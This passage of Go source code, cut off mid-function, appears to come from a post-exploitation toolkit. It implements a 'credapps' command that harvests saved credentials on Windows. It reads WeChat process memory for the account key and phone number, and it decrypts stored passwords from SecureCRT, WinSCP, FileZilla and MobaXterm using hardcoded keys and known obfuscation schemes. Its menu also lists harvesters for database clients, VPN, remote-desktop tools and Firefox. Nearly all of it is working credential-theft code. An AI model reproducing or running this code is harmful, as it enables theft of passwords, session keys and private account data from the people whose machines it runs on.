package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/des"
	"crypto/md5"
	"crypto/sha1"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"encoding/xml"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"syscall"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows"
)

// RegEnumValueW is not in x/sys/windows, use direct syscall
var procRegEnumValueW = advapi32.NewProc("RegEnumValueW")

// ---- Dispatcher ----

func runCredApps(args []string) {
	sub := ""
	if len(args) > 0 {
		sub = args[0]
	}

	// Interactive mode
	if sub == "-i" || sub == "--interactive" {
		credAppsInteractive()
		return
	}

	switch sub {
	case "":
		fmt.Println("=== Application Credentials =================")
		printWeChatCred()
		fmt.Println()
		printSecureCRT()
		printWinSCP()
		printFileZilla()
		printMobaXterm()
		printXmanager()
		printFinalShell()
		printNavicat()
		printDBeaver()
		printHeidiSQL()
		printPLSQLDeveloper()
		printSQLyog()
		fmt.Println()
		printVpnCred()
		fmt.Println()
		printToDeskCred()
		fmt.Println()
		printSunLoginCred()
		fmt.Println()
		printTeamViewerCred()
		fmt.Println()
		printChinesePinyinCred()
		fmt.Println()
		printFirefoxCred()
	case "wechat":
		printWeChatCred()
	case "securecrt":
		printSecureCRT()
	case "winscp":
		printWinSCP()
	case "filezilla":
		printFileZilla()
	case "mobaxterm":
		printMobaXterm()
	case "xmanager":
		printXmanager()
	case "finalshell":
		printFinalShell()
	case "navicat":
		printNavicat()
	case "dbeaver":
		printDBeaver()
	case "heidisql":
		printHeidiSQL()
	case "plsql":
		printPLSQLDeveloper()
	case "sqlyog":
		printSQLyog()
	case "vpn":
		printVpnCred()
	case "todesk":
		printToDeskCred()
	case "sunlogin":
		printSunLoginCred()
	case "teamviewer":
		printTeamViewerCred()
	case "pinyin":
		printChinesePinyinCred()
	case "firefox":
		printFirefoxCred()
	default:
		fmt.Printf("Unknown credapps subcommand: %s\n", sub)
	}
}

func credAppsInteractive() {
	reader := newReader()
	categories := []string{
		"  Messaging",
		"  SSH/Telnet",
		"  FTP/SFTP",
		"  Terminals",
		"  Database",
		"  Remote Desktop",
		"  VPN",
		"  Other",
	}
	allOptions := []string{
		"WeChat",            // 1  Messaging
		"SecureCRT",         // 2  SSH/Telnet
		"WinSCP",            // 3  FTP/SFTP
		"FileZilla",         // 4  FTP/SFTP
		"MobaXterm",         // 5  Terminals
		"Xmanager",          // 6  Terminals
		"FinalShell",        // 7  Terminals
		"Navicat",           // 8  Database
		"DBeaver",           // 9  Database
		"HeidiSQL",          // 10 Database
		"PL/SQL Developer",  // 11 Database
		"SQLyog",            // 12 Database
		"ToDesk",            // 13 Remote Desktop
		"Sunlogin",          // 14 Remote Desktop
		"TeamViewer",        // 15 Remote Desktop
		"VPN",               // 16 VPN
		"Pinyin IME",        // 17 Other
		"Firefox",           // 18 Other
	}
	itemsPerCategory := []int{1, 1, 2, 3, 5, 3, 1, 2}

	selected, _ := showCategorizedMenu(reader, "=== Application Credentials ===", categories, allOptions, itemsPerCategory)
	fmt.Println()

	for _, idx := range selected {
		switch idx {
		case 0:
			printWeChatCred()
		case 1:
			printSecureCRT()
		case 2:
			printWinSCP()
		case 3:
			printFileZilla()
		case 4:
			printMobaXterm()
		case 5:
			printXmanager()
		case 6:
			printFinalShell()
		case 7:
			printNavicat()
		case 8:
			printDBeaver()
		case 9:
			printHeidiSQL()
		case 10:
			printPLSQLDeveloper()
		case 11:
			printSQLyog()
		case 12:
			printToDeskCred()
		case 13:
			printSunLoginCred()
		case 14:
			printTeamViewerCred()
		case 15:
			printVpnCred()
		case 16:
			printChinesePinyinCred()
		case 17:
			printFirefoxCred()
		}
		if idx < len(selected)-1 {
			fmt.Println()
		}
	}
}

// ========================================================================
// WeChat — ReadProcessMemory from WeChat.exe
// ========================================================================

type weChatInfo struct {
	PID       uint32
	Wxid      string
	WeChatID  string
	PhoneNum  string
	WeChatKey string
}

func printWeChatCred() {
	fmt.Println("--- WeChat ---")
	info := huntWeChat()
	if info == nil {
		fmt.Println("  (WeChat not found or no key extracted)")
		return
	}
	fmt.Printf("  PID       : %d\n", info.PID)
	if info.Wxid != "" {
		fmt.Printf("  Wxid      : %s\n", info.Wxid)
	}
	if info.WeChatID != "" {
		fmt.Printf("  WeChatID  : %s\n", info.WeChatID)
	}
	if info.PhoneNum != "" {
		fmt.Printf("  PhoneNum  : %s\n", info.PhoneNum)
	}
	fmt.Printf("  WeChatKey : %s\n", info.WeChatKey)
}

func huntWeChat() *weChatInfo {
	// Find WeChat process
	pid := findProcessPID("WeChat.exe")
	if pid == 0 {
		pid = findProcessPID("WeChat")
	}
	if pid == 0 {
		return nil
	}

	hProcess, err := windows.OpenProcess(windows.PROCESS_VM_READ|windows.PROCESS_QUERY_INFORMATION, false, pid)
	if err != nil {
		return nil
	}
	defer windows.CloseHandle(hProcess)

	// Find WeChatWin.dll module
	modBaseAddr, modBaseSize := findModule(pid, "WeChatWin.dll")
	if modBaseAddr == 0 {
		return nil
	}

	// Find WeChat files path to get wxid
	info := &weChatInfo{PID: pid}
	path := findWeChatFilesPath()

	if path != "" {
		subdirs, _ := os.ReadDir(path)
		for _, d := range subdirs {
			if !d.IsDir() {
				continue
			}
			wxid := d.Name()
			accInfoPath := filepath.Join(path, wxid, "config", "AccInfo.dat")
			userNameBytes := readWeChatAccInfo(wxid, accInfoPath)
			if userNameBytes == nil {
				continue
			}
			info.Wxid = wxid

			// Search for these bytes in WeChatWin.dll memory
			memBuf := make([]byte, modBaseSize)
			if err := windows.ReadProcessMemory(hProcess, modBaseAddr, &memBuf[0], uintptr(modBaseSize), nil); err != nil {
				continue
			}

			matchIdx := bytesIndexOf(memBuf, userNameBytes)
			if matchIdx == -1 {
				continue
			}

			userNameAddr := modBaseAddr + uintptr(matchIdx)

			// WeChatID at +1336
			info.WeChatID = readWeChatString(hProcess, userNameAddr+1336, 32)
			// PhoneNum at -192
			info.PhoneNum = readWeChatString(hProcess, userNameAddr-192, 32)
			// WeChatKey at +1272
			keyHex := readWeChatKey(hProcess, userNameAddr+1272)
			info.WeChatKey = keyHex
			break
		}
	}
	return info
}

func findProcessPID(name string) uint32 {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return 0
	}
	defer windows.CloseHandle(snap)

	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	if err := windows.Process32First(snap, &pe); err != nil {
		return 0
	}
	for {
		exeName := syscall.UTF16ToString(pe.ExeFile[:])
		if strings.EqualFold(exeName, name) {
			return pe.ProcessID
		}
		if err := windows.Process32Next(snap, &pe); err != nil {
			break
		}
	}
	return 0
}

func findModule(pid uint32, name string) (baseAddr uintptr, size uint32) {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPMODULE, pid)
	if err != nil {
		return 0, 0
	}
	defer windows.CloseHandle(snap)

	var me windows.ModuleEntry32
	me.Size = uint32(unsafe.Sizeof(me))
	if err := windows.Module32First(snap, &me); err != nil {
		return 0, 0
	}
	for {
		modName := syscall.UTF16ToString(me.Module[:])
		if strings.EqualFold(modName, name) {
			return me.ModBaseAddr, me.ModBaseSize
		}
		if err := windows.Module32Next(snap, &me); err != nil {
			break
		}
	}
	return 0, 0
}

func findWeChatFilesPath() string {
	// Try config file first
	cfgPath := filepath.Join(os.Getenv("APPDATA"), "Tencent", "WeChat", "All Users", "config", "3ebffe94.ini")
	if data, err := os.ReadFile(cfgPath); err == nil {
		content := strings.TrimSpace(string(data))
		if !strings.EqualFold(content, "MyDocument:") {
			return filepath.Join(content, "WeChat Files")
		}
	}
	// Fallback to registry
	var k windows.Handle
	err := windows.RegOpenKeyEx(windows.HKEY_CURRENT_USER, windows.StringToUTF16Ptr(`Software\Tencent\WeChat`), 0, windows.KEY_READ, &k)
	if err == nil {
		defer windows.RegCloseKey(k)
		var bufLen uint32 = 1024
		buf := make([]uint16, bufLen)
		if err := windows.RegQueryValueEx(k, windows.StringToUTF16Ptr("FileSavePath"), nil, nil, (*byte)(unsafe.Pointer(&buf[0])), &bufLen); err == nil {
			path := syscall.UTF16ToString(buf)
			return filepath.Join(path, "WeChat Files")
		}
	}

	// Default
	docPath, _ := os.UserHomeDir()
	return filepath.Join(docPath, "Documents", "WeChat Files")
}

// AccInfo.dat has: wxid + 6 bytes padding + UserName + 0x1A
func readWeChatAccInfo(wxid string, filePath string) []byte {
	data, err := os.ReadFile(filePath)
	if err != nil {
		return nil
	}
	wxidBytes := []byte(wxid)
	idx := bytesIndexOf(data, wxidBytes)
	if idx == -1 {
		return nil
	}
	start := idx + len(wxidBytes) + 6
	if start >= len(data) {
		return nil
	}
	rear := data[start:]
	end := bytesIndexOf(rear, []byte{0x1A})
	if end != -1 {
		rear = rear[:end]
	}
	return rear
}

func readWeChatString(hProcess windows.Handle, addr uintptr, maxLen int) string {
	buf := make([]byte, maxLen)
	if err := windows.ReadProcessMemory(hProcess, addr, &buf[0], uintptr(maxLen), nil); err != nil {
		return ""
	}
	n := bytesIndexOf(buf, []byte{0})
	if n == -1 || n > maxLen {
		n = maxLen
	}
	return string(buf[:n])
}

func readWeChatKey(hProcess windows.Handle, addr uintptr) string {
	// Read pointer (8 bytes)
	ptrBuf := make([]byte, 8)
	if err := windows.ReadProcessMemory(hProcess, addr, &ptrBuf[0], 8, nil); err != nil {
		return "1"
	}
	keyAddr := uintptr(binary.LittleEndian.Uint64(ptrBuf))

	// Read 32-byte key
	keyBuf := make([]byte, 32)
	if err := windows.ReadProcessMemory(hProcess, keyAddr, &keyBuf[0], 32, nil); err != nil {
		return fmt.Sprintf("2; Error Code: %d", windows.GetLastError())
	}
	return hex.EncodeToString(keyBuf)
}

func bytesIndexOf(haystack, needle []byte) int {
	for i := 0; i <= len(haystack)-len(needle); i++ {
		match := true
		for j := 0; j < len(needle); j++ {
			if haystack[i+j] != needle[j] {
				match = false
				break
			}
		}
		if match {
			return i
		}
	}
	return -1
}

// ========================================================================
// SecureCRT — Registry config + Blowfish / AES decryption
// ========================================================================

type secureCRTEntry struct {
	Name     string
	Hostname string
	Port     string
	Protocol string
	Username string
	Password string
}

func printSecureCRT() {
	fmt.Println("--- SecureCRT ---")
	entries := getSecureCRT()
	if len(entries) == 0 {
		fmt.Println("  (no sessions found)")
		return
	}
	fmt.Printf("  %-30s %-20s %-6s %-8s %s\n", "Name", "Hostname", "Port", "Proto", "Username:Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 90))
	for _, e := range entries {
		cred := e.Password
		if cred == "" {
			cred = "(no pwd)"
		}
		fmt.Printf("  %-30s %-20s %-6s %-8s %s:%s\n",
			truncateString(e.Name, 28), truncateString(e.Hostname, 18), e.Port, e.Protocol, e.Username, cred)
	}
}

func getSecureCRT() []secureCRTEntry {
	var k windows.Handle
	err := windows.RegOpenKeyEx(windows.HKEY_CURRENT_USER, windows.StringToUTF16Ptr(`Software\VanDyke\SecureCRT`), 0, windows.KEY_READ, &k)
	if err != nil {
		return nil
	}
	defer windows.RegCloseKey(k)

	var bufLen uint32 = 1024
	buf := make([]uint16, bufLen)
	if err := windows.RegQueryValueEx(k, windows.StringToUTF16Ptr("Config Path"), nil, nil, (*byte)(unsafe.Pointer(&buf[0])), &bufLen); err != nil {
		return nil
	}
	configPath := syscall.UTF16ToString(buf)
	sessionsPath := filepath.Join(configPath, "Sessions")

	files, err := filepath.Glob(filepath.Join(sessionsPath, "**", "*.ini"))
	if err != nil {
		files, _ = filepath.Glob(filepath.Join(sessionsPath, "*.ini"))
	}
	if len(files) == 0 {
		return nil
	}

	var entries []secureCRTEntry
	for _, f := range files {
		if strings.EqualFold(filepath.Base(f), "__FolderData__.ini") {
			continue
		}
		e := parseSecureCRTIni(f, sessionsPath)
		if e.Username != "" || e.Password != "" {
			entries = append(entries, e)
		}
	}
	return entries
}

func parseSecureCRTIni(path, basePath string) secureCRTEntry {
	data, err := os.ReadFile(path)
	if err != nil {
		return secureCRTEntry{}
	}
	content := string(data)
	e := secureCRTEntry{}

	rel, _ := filepath.Rel(basePath, path)
	e.Name = strings.ReplaceAll(rel, "\\", "/")

	e.Username = readIniValue(content, `S:"Username"`)
	e.Hostname = readIniValue(content, `S:"Hostname"`)
	e.Protocol = readIniValue(content, `S:"Protocol Name"`)

	// Port (hex value in D:"Port")
	portStr := readIniValue(content, `D:"Port"`)
	if portStr != "" {
		if p, err := strconv.ParseInt(portStr, 16, 32); err == nil {
			e.Port = strconv.Itoa(int(p))
		} else {
			e.Port = portStr
		}
	}
	// Try SSH2 port
	if e.Port == "" && e.Protocol == "SSH2" {
		portStr = readIniValue(content, `D:"[SSH2] Port"`)
		if p, err := strconv.ParseInt(portStr, 16, 32); err == nil {
			e.Port = strconv.Itoa(int(p))
		}
	}

	// Password V1
	pwd := readIniValue(content, `S:"Password"`)
	if pwd != "" {
		if d := decryptSecureCRTV1(pwd); d != "" {
			e.Password = "[V1]" + d
		}
	}
	// Password V2 (overrides V1)
	pwd2 := readIniValue(content, `S:"Password V2"`)
	if pwd2 != "" {
		if d := decryptSecureCRTV2(pwd2); d != "" {
			e.Password = "[V2]" + d
		}
	}

	return e
}

func readIniValue(content, key string) string {
	// Match key=value (value may be in quotes or hex)
	re := regexp.MustCompile(regexp.QuoteMeta(key) + `=(.*)`)
	m := re.FindStringSubmatch(content)
	if len(m) < 2 {
		return ""
	}
	return strings.TrimSpace(m[1])
}

// SecureCRT V1: double Blowfish CBC with zero IV
var secureCRTV1Key = []byte{0x24, 0xA6, 0x3D, 0xDE, 0x5B, 0xD3, 0xB3, 0x82, 0x9C, 0x7E, 0x06, 0xF4, 0x08, 0x16, 0xAA, 0x07}
var secureCRTV1IV = []byte{0x5F, 0xB0, 0x45, 0xA2, 0x94, 0x17, 0xD9, 0x16, 0xC6, 0xC6, 0xA2, 0xFF, 0x06, 0x41, 0x82, 0xB7}

func decryptSecureCRTV1(enc string) string {
	if enc == "" {
		return ""
	}
	// Strip prefix
	if strings.HasPrefix(enc, "u") {
		enc = enc[1:]
	} else if strings.HasPrefix(enc, "02:") {
		enc = enc[3:]
	}
	data, err := hex.DecodeString(enc)
	if err != nil || len(data) < 8 {
		return ""
	}

	// First pass: Blowfish CBC with v1Key, zero IV
	bf := newBlowfish()
	bf.init(secureCRTV1Key)
	bf.iv = make([]byte, 8)
	pass1 := bf.decryptCBC(data)

	if len(pass1) < 8 {
		return ""
	}
	// Strip first 4 and last 4 bytes
	intermediate := pass1[4 : len(pass1)-4]
	if len(intermediate) == 0 {
		return ""
	}

	// Second pass: Blowfish CBC with v1IV, zero IV
	bf2 := newBlowfish()
	bf2.init(secureCRTV1IV)
	bf2.iv = make([]byte, 8)
	pass2 := bf2.decryptCBC(intermediate)

	// Interpret as UTF-16LE
	u16 := make([]uint16, 0, len(pass2)/2)
	for i := 0; i+1 < len(pass2); i += 2 {
		u16 = append(u16, binary.LittleEndian.Uint16(pass2[i:]))
	}
	return string(utf16.Decode(u16))
}

// SecureCRT V2: SHA256("") → AES-256-CBC zero IV, Zeros padding, first 4 bytes = length
func decryptSecureCRTV2(enc string) string {
	if strings.HasPrefix(enc, "02:") {
		enc = enc[3:]
	}
	data, err := hex.DecodeString(enc)
	if err != nil || len(data) < 4 {
		return ""
	}

	key := sha256.Sum256([]byte(""))
	iv := make([]byte, 16)

	block, err := aes.NewCipher(key[:])
	if err != nil {
		return ""
	}
	mode := cipher.NewCBCDecrypter(block, iv)
	dec := make([]byte, len(data))
	mode.CryptBlocks(dec, data)

	// Remove Zeros padding
	dec = trimRightZeros(dec)
	if len(dec) < 4 {
		return ""
	}
	pwdLen := int(binary.LittleEndian.Uint32(dec[:4]))
	if pwdLen > len(dec)-4 {
		return ""
	}
	return string(dec[4 : 4+pwdLen])
}

func trimRightZeros(b []byte) []byte {
	i := len(b)
	for i > 0 && b[i-1] == 0 {
		i--
	}
	return b[:i]
}

// ========================================================================
// WinSCP — Custom XOR obfuscation
// ========================================================================

type winSCPEntry struct {
	Host     string
	UserName string
	Password string
}

func printWinSCP() {
	fmt.Println("--- WinSCP ---")
	entries := getWinSCP()
	if len(entries) == 0 {
		fmt.Println("  (no sessions found)")
		return
	}
	fmt.Printf("  %-30s %-20s %s\n", "Host", "Username", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 70))
	for _, e := range entries {
		fmt.Printf("  %-30s %-20s %s\n",
			truncateString(e.Host, 28), truncateString(e.UserName, 18), e.Password)
	}
}

func getWinSCP() []winSCPEntry {
	// First try registry
	var entries []winSCPEntry
	var k windows.Handle
	err := windows.RegOpenKeyEx(windows.HKEY_CURRENT_USER, windows.StringToUTF16Ptr(`Software\Martin Prikryl\WinSCP 2\Sessions`), 0, windows.KEY_READ, &k)
	if err == nil {
		defer windows.RegCloseKey(k)
		entries = readWinSCPRegistry(k)
	}
	if len(entries) > 0 {
		return entries
	}
	// Try config file
	return readWinSCPIni()
}

func readWinSCPRegistry(k windows.Handle) []winSCPEntry {
	var entries []winSCPEntry
	var idx uint32
	for {
		var nameBuf [256]uint16
		var nameLen uint32 = 256
		err := windows.RegEnumKeyEx(k, idx, &nameBuf[0], &nameLen, nil, nil, nil, nil)
		if err != nil {
			break
		}
		idx++
		sessionName := syscall.UTF16ToString(nameBuf[:nameLen])

		var sk windows.Handle
		err = windows.RegOpenKeyEx(k, windows.StringToUTF16Ptr(sessionName), 0, windows.KEY_READ, &sk)
		if err != nil {
			continue
		}
		host := readRegString(sk, "HostName")
		user := readRegString(sk, "UserName")
		pwd := readRegString(sk, "Password")
		windows.RegCloseKey(sk)

		if host != "" && user != "" && pwd != "" {
			dec := decryptWinSCP(host, user, pwd)
			entries = append(entries, winSCPEntry{Host: host, UserName: user, Password: dec})
		}
	}
	return entries
}

func readWinSCPIni() []winSCPEntry {
	iniPath := filepath.Join(os.Getenv("APPDATA"), "winscp.ini")
	data, err := os.ReadFile(iniPath)
	if err != nil {
		return nil
	}
	var entries []winSCPEntry
	var currentHost, currentUser, currentPwd string
	inSession := false
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, "[Sessions\\") {
			if inSession && currentHost != "" && currentUser != "" && currentPwd != "" {
				dec := decryptWinSCP(currentHost, currentUser, currentPwd)
				entries = append(entries, winSCPEntry{Host: currentHost, UserName: currentUser, Password: dec})
			}
			inSession = true
			currentHost, currentUser, currentPwd = "", "", ""
			continue
		}
		if inSession {
			if strings.HasPrefix(line, "HostName=") {
				currentHost = line[9:]
			} else if strings.HasPrefix(line, "UserName=") {
				currentUser = line[9:]
			} else if strings.HasPrefix(line, "Password=") {
				currentPwd = line[9:]
			}
		}
	}
	if inSession && currentHost != "" && currentUser != "" && currentPwd != "" {
		dec := decryptWinSCP(currentHost, currentUser, currentPwd)
		entries = append(entries, winSCPEntry{Host: currentHost, UserName: currentUser, Password: dec})
	}
	return entries
}

const (
	winSCPMagic  = 0xA3
	winSCPFFlag = 0xFF
)

func decryptWinSCP(host, user, pwd string) string {
	bases := "0123456789ABCDEF"
	nextChar := func(s string) (byte, string) {
		if len(s) < 2 {
			return 0, ""
		}
		fv := strings.IndexByte(bases, s[0]) * 16
		sv := strings.IndexByte(bases, s[1])
		if fv < 0 || sv < 0 {
			return 0, ""
		}
		added := fv + sv
		ch := byte((((^added ^ winSCPMagic) % 256) + 256) % 256)
		return ch, s[2:]
	}

	flag, rem := nextChar(pwd)
	if rem == "" {
		return ""
	}
	storedFlag := flag

	var length byte
	if storedFlag == winSCPFFlag {
		flag, rem = nextChar(rem)
		flag, rem = nextChar(rem)
		length = flag
	} else {
		length = flag
	}

	flag, rem = nextChar(rem)
	if int(flag)*2 > len(rem) {
		return ""
	}
	rem = rem[flag*2:]

	clearPwd := make([]byte, 0, length)
	for i := byte(0); i < length; i++ {
		var ch byte
		ch, rem = nextChar(rem)
		clearPwd = append(clearPwd, ch)
	}

	result := string(clearPwd)
	if storedFlag == winSCPFFlag {
		unicodeKey := user + host
		if len(result) >= len(unicodeKey) && result[:len(unicodeKey)] == unicodeKey {
			result = result[len(unicodeKey):]
		} else {
			result = ""
		}
	}
	return result
}

// ========================================================================
// FileZilla — Base64 from XML
// ========================================================================

type fileZillaEntry struct {
	Host     string
	Port     int
	UserName string
	Password string
}

func printFileZilla() {
	fmt.Println("--- FileZilla ---")
	entries := getFileZilla()
	if len(entries) == 0 {
		fmt.Println("  (no saved servers found)")
		return
	}
	fmt.Printf("  %-30s %-6s %-20s %s\n", "Host", "Port", "Username", "Password")
	fmt.Printf("  %s\n", strings.Repeat("-", 70))
	for _, e := range entries {
		fmt.Printf("  %-30s %-6d %-20s %s\n",
			truncateString(e.Host, 28), e.Port, truncateString(e.UserName, 18), e.Password)
	}
}

type fileZillaXML struct {
	RecentServers *struct {
		Servers []struct {
			Host string `xml:"Host"`
			Port string `xml:"Port"`
			User string `xml:"User"`
			Pass string `xml:"Pass"`
		} `xml:"Server"`
	} `xml:"RecentServers"`
	Servers []struct {
		Host string `xml:"Host"`
		Port string `xml:"Port"`
		User string `xml:"User"`
		Pass string `xml:"Pass"`
	} `xml:"Server"`
}

func getFileZilla() []fileZillaEntry {
	cfgPath := filepath.Join(os.Getenv("APPDATA"), "FileZilla", "recentservers.xml")
	data, err := os.ReadFile(cfgPath)
	if err != nil {
		return nil
	}
	// FileZilla XML has encoding issues, try to parse anyway
	var fz fileZillaXML
	_ = xml.Unmarshal(data, &fz)

	var entries []fileZillaEntry
	servers := fz.Servers
	if fz.RecentServers != nil {
		servers = fz.RecentServers.Servers
	}
	for _, s := range servers {
		host := strings.TrimSpace(s.Host)
		user := strings.TrimSpace(s.User)
		if host == "" || user == "" {
			continue
		}
		port, _ := strconv.Atoi(strings.TrimSpace(s.Port))
		pwd := ""
		if s.Pass != "" {
			if b, err := base64.StdEncoding.DecodeString(strings.TrimSpace(s.Pass)); err == nil {
				pwd = string(b)
			}
		}
		entries = append(entries, fileZillaEntry{Host: host, Port: port, UserName: user, Password: pwd})
	}
	return entries
}

// ========================================================================
// MobaXterm — INI/Registry + custom XOR / DPAPI+AES
// ========================================================================

type mobaXtermEntry struct {
	Name     string
	Username string
	Password string
}

type mobaXtermPwd struct {
	Protocol   string
	Username   string
	Servername string
	Password   string
}

func printMobaXterm() {
	fmt.Println("--- MobaXterm ---")
	creds, pwds := getMobaXterm()
	if len(creds) == 0 && len(pwds) == 0 {
		fmt.Println("  (no credentials found)")
		return
	}
	for _, c := range creds {
		fmt.Printf("  [Cred] %s | %s | %s\n", c.Name, c.Username, c.Password)
	}
	for _, p := range pwds {
		fmt.Printf("  [Pwd]  %s | %s@%s | %s\n", p.Protocol, p.Username, p.Servername, p.Password)
	}
}

var dpapiHeader = []byte{0x01, 0x00, 0x00, 0x00, 0xd0, 0x8c, 0x9d, 0xdf, 0x01, 0x15, 0xd1, 0x11, 0x8c, 0x7a, 0x00, 0xc0, 0x4f, 0xc2, 0x97, 0xeb}

func getMobaXterm() ([]mobaXtermEntry, []mobaXtermPwd) {
	// Try registry first (Installer Edition)
	sessionP := readRegStringPath(`Software\Mobatek\MobaXterm`, "SessionP")
	masterPwd := readRegStringPath(`Software\Mobatek\MobaXterm\M`, "")

	var creds []mobaXtermEntry
	var pwds []mobaXtermPwd

	if sessionP != "" {
		parseMobaXtermRegistry(&creds, &pwds, sessionP, masterPwd)
	}

	if len(creds) == 0 && len(pwds) == 0 {
		// Try INI file
		iniPath := findMobaXtermIni()
		if iniPath != "" {
			parseMobaXtermIni(iniPath, &creds, &pwds)
		}
	}
	return creds, pwds
}

func findMobaXtermIni() string {
	paths := []string{
		filepath.Join(os.Getenv("APPDATA"), "MobaXterm", "MobaXterm.ini"),
		filepath.Join(homeDir(), "Documents", "MobaXterm", "MobaXterm.ini"),
	}
	for _, p := range paths {
		if _, err := os.Stat(p); err == nil {
			return p
		}
	}
	return ""
}

func homeDir() string {
	d, _ := os.UserHomeDir()
	return d
}

func parseMobaXtermIni(path string, creds *[]mobaXtermEntry, pwds *[]mobaXtermPwd) {
	data, err := os.ReadFile(path)
	if err != nil {
		return
	}
	lines := strings.Split(string(data), "\n")
	sessionP := ""
	for _, line := range lines {
		if strings.HasPrefix(line, "SessionP=") {
			sessionP = strings.TrimSpace(line[9:])
			break
		}
	}
	if sessionP == "" {
		return
	}

	// Read master password from [Sesspass] section
	masterPwd := ""
	inSesspass := false
	searchKey := os.Getenv("USERNAME") + "@" + getHostname()
	searchKey = strings.ReplaceAll(searchKey, " ", "")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "[Sesspass]" {
			inSesspass = true
			continue
		} else if inSesspass && line == "" {
			inSesspass = false
		} else if inSesspass {
			if parts := strings.SplitN(line, "=", 2); len(parts) == 2 && strings.EqualFold(strings.TrimSpace(parts[0]), searchKey) {
				masterPwd = strings.TrimSpace(parts[1])
			}
		}
	}

	inCredentials := false
	inPasswords := false
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "[Credentials]" {
			inCredentials = true
			inPasswords = false
			continue
		} else if line == "[Passwords]" {
			inPasswords = true
			inCredentials = false
			continue
		} else if strings.HasPrefix(line, "[") {
			inCredentials = false
			inPasswords = false
		}

		if inCredentials {
			if parts := strings.SplitN(line, "=", 2); len(parts) == 2 {
				credParts := strings.SplitN(parts[1], ":", 2)
				if len(credParts) == 2 {
					dec := decryptMobaXterm(sessionP, masterPwd, strings.TrimSpace(credParts[1]))
					*creds = append(*creds, mobaXtermEntry{
						Name:     strings.TrimSpace(parts[0]),
						Username: strings.TrimSpace(credParts[0]),
						Password: dec,
					})
				}
			}
		}

		if inPasswords {
			if parts := strings.SplitN(line, "=", 2); len(parts) == 2 {
				nameParts := strings.SplitN(parts[0], ":", 2)
				if len(nameParts) == 2 {
					userServer := strings.SplitN(nameParts[1], "@", 2)
					if len(userServer) == 2 {
						dec := decryptMobaXterm(sessionP, masterPwd, strings.TrimSpace(parts[1]))
						*pwds = append(*pwds, mobaXtermPwd{
							Protocol:   strings.TrimSpace(nameParts[0]),
							Username:   strings.TrimSpace(userServer[0]),
							Servername: strings.TrimSpace(userServer[1]),
							Password:   dec,
						})
					}
				}
			}
		}
	}
}

func parseMobaXtermRegistry(creds *[]mobaXtermEntry, pwds *[]mobaXtermPwd, sessionP, masterPwd string) {
	// Credentials from MobaXterm\C
	var ck windows.Handle
	err := windows.RegOpenKeyEx(windows.HKEY_CURRENT_USER, windows.StringToUTF16Ptr(`Software\Mobatek\MobaXterm\C`), 0, windows.KEY_READ, &ck)
	if err == nil {
		defer windows.RegCloseKey(ck)
		var idx uint32
		for {
			var nameBuf [1024]uint16
			var nameLen uint32 = 1024
			ret, _, _ := procRegEnumValueW.Call(
				uintptr(ck),
				uintptr(idx),
				uintptr(unsafe.Pointer(&nameBuf[0])),
				uintptr(unsafe.Pointer(&nameLen)),
				0, 0, 0, 0,
			)
			if ret != 0 {
				break
			}
			idx++
			name := syscall.UTF16ToString(nameBuf[:nameLen])
			val := readRegString(ck, name)
			if val != "" {
				parts := strings.SplitN(val, ":", 2)
				if len(parts) == 2 {
					dec := decryptMobaXterm(sessionP, masterPwd, strings.TrimSpace(parts[1]))
					*creds = append(*creds, mobaXtermEntry{
						Name:     name,
						Username: strings.TrimSpace(parts[0]),
						Password: dec,
					})
				}
			}
		}
	}

	// Passwords from MobaXterm\P
	var pk windows.Handle
	err = windows.RegOpenKeyEx(windows.HKEY_CURRENT_USER, windows.StringToUTF16Ptr(`Software\Mobatek\MobaXterm\P`), 0, windows.KEY_READ, &pk)
	if err == nil {
		defer windows.RegCloseKey(pk)
		var idx uint32
		for {
			var nameBuf [1024]uint16
			var nameLen uint32 = 1024
			ret, _, _ := procRegEnumValueW.Call(
				uintptr(pk),
				uintptr(idx),
				uintptr(unsafe.Pointer(&nameBuf[0])),
				uintptr(unsafe.Pointer(&nameLen)),
				0, 0, 0, 0,
			)
			if ret != 0 {
				break
			}
			idx++
			fullName := syscall.UTF16ToString(nameBuf[:nameLen])
			val := readRegString(pk, fullName)
			if val != "" {
				nameParts := strings.SplitN(fullName, ":", 2)
				if len(nameParts) == 2 {
					userServer := strings.SplitN(nameParts[1], "@", 2)
					if len(userServer) == 2 {
						dec := decryptMobaXterm(sessionP, masterPwd, val)
						*pwds = append(*pwds, mobaXtermPwd{
							Protocol:   strings.TrimSpace(nameParts[0]),
							Username:   strings.TrimSpace(userServer[0]),
							Servername: strings.TrimSpace(userServer[1]),
							Password:   dec,
						})
					}
				}
			}
		}
	}
}

func decryptMobaXterm(sessionP, masterPwd, ciphertext string) string {
	if ciphertext == "" {
		return ""
	}
	if masterPwd != "" {
		return decryptMobaXtermWithMaster(sessionP, masterPwd, ciphertext)
	}
	return decryptMobaXtermNoMaster(sessionP, ciphertext)
}

// With master password: DPAPI → AES-256-CFB
func decryptMobaXtermWithMaster(sessionP, masterPwd, ciphertext string) string {
	masterBytes, err := base64.StdEncoding.DecodeString(masterPwd)
	if err != nil {
		return ""
	}

	// Build DPAPI blob with header
	fullData := make([]byte, len(dpapiHeader)+len(masterBytes))
	copy(fullData, dpapiHeader)
	copy(fullData[len(dpapiHeader):], masterBytes)

	// DPAPI unprotect with sessionP as entropy
	temp, err := dpapiDecryptWithEntropy(fullData, []byte(sessionP))
	if err != nil {
		return ""
	}

	// temp is base64 of (aesKey(32) + ?)
	tempStr := strings.TrimSpace(string(temp))
	aesKeyData, err := base64.StdEncoding.DecodeString(tempStr)
	if err != nil || len(aesKeyData) < 32 {
		return ""
	}
	aesKey := aesKeyData[:32]

	// IV = AES-ECB(zeros, aesKey), first 16 bytes
	block, _ := aes.NewCipher(aesKey)
